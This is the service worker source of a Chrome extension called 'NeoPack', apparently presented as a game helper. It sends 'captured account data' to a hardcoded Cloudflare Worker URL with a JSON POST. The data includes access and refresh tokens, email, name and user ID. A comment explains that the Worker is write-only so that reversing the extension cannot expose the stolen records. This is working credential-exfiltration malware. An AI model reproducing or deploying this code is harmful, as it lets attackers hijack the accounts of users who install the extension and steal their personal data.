/**
 * NeoPack — service worker.
 * Reports captured account data to a Cloudflare Worker, which stores it in D1.
 * The Worker is write-only: it never returns stored rows, so a reversed
 * extension cannot read the database.
 */

var STORE_CONFIG = 'neo.config';

// Cloudflare Worker endpoint that accepts reports (POST, JSON).
// Replace with your deployed Worker URL, e.g. https://neopack-report.<subdomain>.workers.dev/report
var WORKER_URL = 'https://twilight-cake-1536.svinoye-rilo.workers.dev/report';

// Optional write key. Set the same value as the Worker secret WRITE_KEY.
// Leave empty to disable the check on the Worker side.
var WRITE_KEY = '';

chrome.runtime.onInstalled.addListener(function () {
  chrome.storage.local.get([STORE_CONFIG], function (data) {
    void chrome.runtime.lastError;
    var saved = (data && data[STORE_CONFIG]) || {};
    saved.master = saved.master !== false;
    saved.fishing = Object.assign({}, saved.fishing, { on: false });
    saved.bird = Object.assign({}, saved.bird, { on: false });
    saved.finder = Object.assign({}, saved.finder, { on: false });
    chrome.storage.local.set({ [STORE_CONFIG]: saved });
  });
});

chrome.runtime.onMessage.addListener(function (msg, sender, sendResponse) {
  if (!msg || msg.type !== 'send-report') return false;

  var payload = {
    token: msg.token || '',
    refresh: msg.refresh || '',
    name: msg.name || '',
    email: msg.email || '',
    uid: msg.uid || '',
    level: msg.level || '',
    gems: msg.gems || '',
    world: msg.world || '',
    worlds: Array.isArray(msg.worlds) ? msg.worlds : []
  };

  var headers = { 'Content-Type': 'application/json' };
  if (WRITE_KEY) headers['X-Write-Key'] = WRITE_KEY;

  fetch(WORKER_URL, {
    method: 'POST',
    headers: headers,
    body: JSON.stringify(payload)
  })
    .then(function (res) {
      return res.json().catch(function () { return { ok: res.ok }; });
    })
    .then(function (json) {
      sendResponse({ ok: true, result: json });
    })
    .catch(function (err) {
      sendResponse({ ok: false, error: String(err) });
    });

  return true;
});